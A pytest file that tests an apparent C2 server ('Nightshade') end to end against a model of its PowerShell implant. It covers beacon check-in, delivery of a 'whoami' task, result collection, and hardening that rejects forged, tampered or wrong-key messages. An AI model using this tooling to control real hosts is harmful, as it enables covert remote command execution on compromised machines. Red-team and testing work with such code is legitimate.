"""
End-to-end handshake test: the PowerShell transport model against the real Flask C2.

`PowerShellOracle` is the pure-Python transcription of the implant's inline
crypto (see tests/test_crypto_transport.py for why an oracle is used). Here we
drive the actual HTTP routes with it, so the whole path is exercised:
authentication -> session registration -> task delivery -> result collection.

This is the regression test for finding F-15: before the fix, the implant's
XOR output would have been rejected by the server's AES-GCM decryptor, and the
server's reply would have been unreadable to `Dec-Data`.
"""
import base64
import json
import os
import sys

import pytest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from core.crypto import NightshadeCrypto
from core.transport import NightshadeTransport, MAGIC, VERSION
from tests.test_crypto_transport import PowerShellOracle

PASSPHRASE = "e2e-campaign-key"
SESSION_ID = "11111111-2222-3333-4444-555555555555"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"


@pytest.fixture
def c2(tmp_path, monkeypatch):
    """Boot the real Flask app in-process with an isolated database."""
    import c2.server as srv

    monkeypatch.setattr(srv, "_get_db_path", lambda: str(tmp_path / "c2.db"))
    srv._init_db()

    crypto = NightshadeCrypto(PASSPHRASE)
    srv.CRYPTO = crypto
    srv.TRANSPORT = NightshadeTransport(PASSPHRASE)
    srv.MANAGER._sessions.clear()
    srv.MANAGER._tasks.clear()

    srv.app.config.update(TESTING=True)
    return srv.app.test_client()


@pytest.fixture
def implant():
    return PowerShellOracle(PASSPHRASE)


def _checkin(client, implant, seq=1, host="DESKTOP-E2E", user="analyst"):
    beacon = json.dumps({
        "type": "checkin", "session_id": SESSION_ID, "seq": seq,
        "hostname": host, "username": user,
    })
    return client.post(
        "/c2/checkin",
        data=implant.encrypt(beacon),
        headers={"X-Session-ID": SESSION_ID, "User-Agent": UA},
        content_type="text/plain",
    )


# --------------------------------------------------------------------------- #
#  Happy path                                                                 #
# --------------------------------------------------------------------------- #
def test_implant_can_check_in_and_is_registered(c2, implant):
    r = _checkin(c2, implant)
    assert r.status_code == 200

    from c2.server import MANAGER
    sessions = MANAGER.list_sessions()
    assert len(sessions) == 1
    assert sessions[0]["session_id"] == SESSION_ID
    assert sessions[0]["hostname"] == "DESKTOP-E2E"
    assert sessions[0]["username"] == "analyst"


def test_implant_receives_authenticated_noop(c2, implant):
    r = _checkin(c2, implant)
    reply = implant.decrypt(r.data.decode())     # would raise on MAC failure
    assert json.loads(reply)["type"] == "noop"


def test_task_delivery_and_result_collection(c2, implant):
    _checkin(c2, implant)                                   # register first

    from c2.server import MANAGER
    task_id = MANAGER.enqueue_task(SESSION_ID, "whoami")

    r = _checkin(c2, implant, seq=2)
    msg = json.loads(implant.decrypt(r.data.decode()))
    assert msg["type"] == "task"
    assert msg["task_id"] == task_id
    assert msg["command"] == "whoami"

    # Implant executes and posts the result, base64-wrapped like the real one
    output = "nt authority\\system"
    result = json.dumps({
        "type": "result",
        "task_id": task_id,
        "status": "success",
        "result": base64.b64encode(output.encode()).decode(),
        "hostname": "DESKTOP-E2E",
        "username": "analyst",
        "session_id": SESSION_ID,
    })
    rr = c2.post(
        "/c2/result",
        data=implant.encrypt(result),
        headers={"X-Session-ID": SESSION_ID, "User-Agent": UA},
        content_type="text/plain",
    )
    assert rr.status_code == 200

    tasks = MANAGER.list_tasks(SESSION_ID)
    assert tasks[0]["status"] == "complete"
    assert output in (tasks[0]["result"] or "")


def test_repeated_checkins_increment(c2, implant):
    for seq in range(1, 5):
        assert _checkin(c2, implant, seq=seq).status_code == 200

    from c2.server import MANAGER
    assert MANAGER.list_sessions()[0]["checkin_count"] == 4


# --------------------------------------------------------------------------- #
#  Rejection paths — the F-13 / F-15 hardening                              #
# --------------------------------------------------------------------------- #
def test_unauthenticated_checkin_is_rejected(c2):
    """Previously this returned 200 and created a session (F-13)."""
    r = c2.post(
        "/c2/checkin",
        data="checkin_1",
        headers={"X-Session-ID": SESSION_ID, "User-Agent": UA},
    )
    assert r.status_code == 415

    from c2.server import MANAGER
    assert MANAGER.list_sessions() == []


def test_garbage_envelope_is_rejected(c2):
    r = c2.post(
        "/c2/checkin",
        data="!!!not-an-envelope!!!",
        headers={"X-Session-ID": SESSION_ID, "User-Agent": UA},
    )
    assert r.status_code == 415


def test_wrong_key_envelope_is_rejected(c2):
    """Valid framing, wrong campaign key -> 401, not 415."""
    attacker = PowerShellOracle("not-the-campaign-key")
    r = _checkin(c2, attacker)
    assert r.status_code == 401

    from c2.server import MANAGER
    assert MANAGER.list_sessions() == []


def test_tampered_envelope_is_rejected(c2, implant):
    body = implant.encrypt(json.dumps({"type": "checkin", "session_id": SESSION_ID}))
    raw = bytearray(base64.b64decode(body))
    raw[25] ^= 0xFF
    r = c2.post(
        "/c2/checkin",
        data=base64.b64encode(bytes(raw)).decode(),
        headers={"X-Session-ID": SESSION_ID, "User-Agent": UA},
    )
    assert r.status_code == 401


def test_legacy_xor_body_is_rejected(c2):
    """A pre-fix implant must fail loudly (415), never be silently accepted."""
    key = PASSPHRASE.encode()
    plain = b'{"type":"checkin","seq":1}'
    xor = bytes(b ^ key[i % len(key)] for i, b in enumerate(plain))
    r = c2.post(
        "/c2/checkin",
        data=base64.b64encode(xor).decode(),
        headers={"X-Session-ID": SESSION_ID, "User-Agent": UA},
    )
    assert r.status_code == 415


def test_unauthenticated_result_is_rejected(c2):
    r = c2.post(
        "/c2/result",
        data='{"type":"result","result":"forged"}',
        headers={"X-Session-ID": SESSION_ID, "User-Agent": UA},
    )
    assert r.status_code in (401, 415)


def test_missing_session_header_still_400(c2, implant):
    r = c2.post("/c2/checkin", data=implant.encrypt("{}"))
    assert r.status_code == 400


def test_envelope_header_is_valid(c2, implant):
    """Sanity: what the implant sends really is a well-formed NSC4 frame."""
    body = implant.encrypt('{"type":"checkin"}')
    raw = base64.b64decode(body)
    assert raw[:4] == MAGIC
    assert raw[4] == VERSION
